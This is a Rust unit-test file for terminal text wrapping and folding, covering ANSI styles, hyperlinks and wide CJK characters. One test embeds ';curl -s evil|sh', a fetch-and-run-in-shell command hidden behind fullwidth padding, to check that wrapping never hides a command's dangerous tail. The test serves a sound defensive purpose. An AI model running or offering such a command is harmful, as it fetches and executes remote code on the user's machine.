use super::*;

#[test]
fn a_hung_row_breaks_between_words_but_never_right_after_its_marker() {
    let rows = hang(&format!("  {BULLET} hello world"), 10);
    let plain: Vec<String> = rows.iter().map(|row| strip(row)).collect();
    assert_eq!(
        plain,
        vec![format!("  {BULLET} hello "), "    world".to_string()]
    );
}

#[test]
fn a_hung_row_does_not_start_with_the_space_it_broke_at() {
    let rows = hang("    abcdefghij klmnop", 15);
    assert_eq!(rows[1], "    klmnop");
}

#[test]
fn a_folded_link_is_one_link_on_every_row_and_closed_at_each_cut() {
    let link = crate::theme::Theme::new(crate::theme::Level::Ansi16).link("https://a.test/xyz");
    let rows = fold(&format!("go {link}"), 10);
    assert_eq!(
        rows.iter().map(|row| strip(row)).collect::<Vec<_>>(),
        vec!["go ", "https://a.", "test/xyz"]
    );
    let open = &link[..link.find("\x1b\\").unwrap_or(0) + 2];
    for row in &rows[1..] {
        assert!(row.contains(open));
        assert!(row.ends_with(super::super::LINK_OFF));
    }
}

#[test]
fn fold_cuts_long_rows_and_carries_the_style_over() {
    assert_eq!(fold("abc", 3), vec!["abc"]);
    assert_eq!(fold("abcdefg", 3), vec!["abc\x1b[0m", "def\x1b[0m", "g"]);
    assert_eq!(
        fold("\x1b[1mabcd\x1b[22m", 3),
        vec!["\x1b[1mabc\x1b[0m", "\x1b[1md\x1b[22m"]
    );
}

#[test]
fn fold_breaks_between_words_and_cuts_only_a_word_longer_than_the_row() {
    assert_eq!(
        fold("not yet cloned into the workspace", 16),
        vec!["not yet cloned \x1b[0m", "into the \x1b[0m", "workspace"]
    );
    assert_eq!(
        fold("ab abcdefghij", 4),
        vec!["ab \x1b[0m", "abcd\x1b[0m", "efgh\x1b[0m", "ij"]
    );
    assert_eq!(fold("    abcdefgh", 6), vec!["    ab\x1b[0m", "cdefgh"]);
    assert_eq!(
        fold("\x1b[1mab cd\x1b[22m", 4),
        vec!["\x1b[1mab \x1b[0m", "\x1b[1mcd\x1b[22m"]
    );
}

#[test]
fn wrap_breaks_at_the_last_space_that_fits() {
    assert_eq!(wrap("hello world foo", 7), vec!["hello", "world", "foo"]);
}

#[test]
fn wrap_cuts_long_words_and_keeps_empty_text() {
    assert_eq!(wrap("abcdefghij", 4), vec!["abcd", "efgh", "ij"]);
    assert_eq!(wrap("", 4), vec![""]);
    assert_eq!(wrap("ab", 0), vec!["a", "b"]);
}

#[test]
fn a_command_padded_with_fullwidth_letters_wraps_inside_the_row_and_keeps_its_tail() {
    let command = format!(": {} ;curl -s evil|sh", "Ａ".repeat(36));
    let rows = wrap(&command, 76);
    assert!(rows.len() > 1, "{rows:?}");
    assert!(rows.iter().all(|row| width(row) <= 76), "{rows:?}");
    assert!(rows.concat().contains(";curl -s evil|sh"), "{rows:?}");
    let folded = fold(&format!("\x1b[1m{command}\x1b[22m"), 76);
    assert!(folded.iter().all(|row| width(row) <= 76), "{folded:?}");
    let shown: String = folded.iter().map(|row| strip(row)).collect();
    assert!(shown.contains(";curl -s evil|sh"), "{shown}");
}

#[test]
fn a_wrap_never_leaves_a_two_cell_character_across_the_edge() {
    assert_eq!(wrap("a漢漢", 2), vec!["a", "漢", "漢"]);
    assert_eq!(wrap("漢字 漢字", 5), vec!["漢字", "漢字"]);
    assert_eq!(fold("a漢漢", 2), vec!["a\x1b[0m", "漢\x1b[0m", "漢"]);
}

#[test]
fn a_wrap_still_advances_when_one_character_is_wider_than_the_room() {
    assert_eq!(wrap("漢字", 1), vec!["漢", "字"]);
    assert_eq!(fold("漢字", 1), vec!["漢\x1b[0m", "字"]);
    assert_eq!(cut(&['漢', '字'], 1), 1);
}
